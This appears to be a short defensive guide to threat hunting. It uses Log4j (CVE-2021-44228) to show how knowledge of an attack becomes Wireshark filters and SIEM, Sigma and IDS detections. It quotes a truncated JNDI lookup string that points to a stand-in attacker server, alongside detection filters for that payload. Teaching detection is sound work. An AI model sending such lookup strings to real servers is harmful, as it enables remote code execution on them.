# 1. Research first, then filter

A good investigation starts **before** opening Wireshark, a SIEM or an EDR console. Knowing what a threat looks like tells you exactly what to search for. Without research, you scroll and hope; with it, you build targeted filters.

## The process

1. **Learn how the attack works.** What does the attacker send, and what happens next?
2. **List its fingerprints.** Protocols, methods, strings, ports, record types, file names.
3. **Turn each fingerprint into a filter or query.**
4. **Then open the tool** and hunt with purpose.

## Example: Log4j (CVE-2021-44228)

**How it works:** the attacker sends a string such as `${jndi:ldap://attacker-server/...}` in a field the server logs (often the User-Agent). A vulnerable server fetches and runs code from the attacker's server.

| What research tells you | Wireshark filter |
|---|---|
| The attack usually starts with a POST request | `http.request.method == "POST"` |
| It contains the string `jndi` | `frame contains "jndi"` |
| Payloads are often hidden in the User-Agent | `http.user_agent contains "$"` |
| Commands are often base64-encoded (may end in `==`) | `http.user_agent contains "=="` |
| A known exploit file name is `Exploit.class` | `frame contains "Exploit"` |

## The same research works everywhere

The fingerprints you collect don't only become Wireshark filters. They also become:

- **KQL queries** in Microsoft Sentinel or Defender Advanced Hunting
- **Sigma rules** (vendor-neutral detection rules)
- **IDS signatures** (Snort, Suricata)
- **EDR custom detections**

## Where to research

| Source | Use it for |
|---|---|
| CISA advisories and the KEV catalogue | Actively exploited vulnerabilities |
| The DFIR Report | Real intrusion walkthroughs |
| MITRE ATT&CK | Techniques, procedures and detection ideas |
| Vendor threat blogs (Microsoft, Sophos, CrowdStrike and others) | New campaigns and indicators |

## Key takeaway

Research the threat's known indicators and behaviour first, then turn them into targeted filters or queries. It keeps the investigation focused and repeatable.
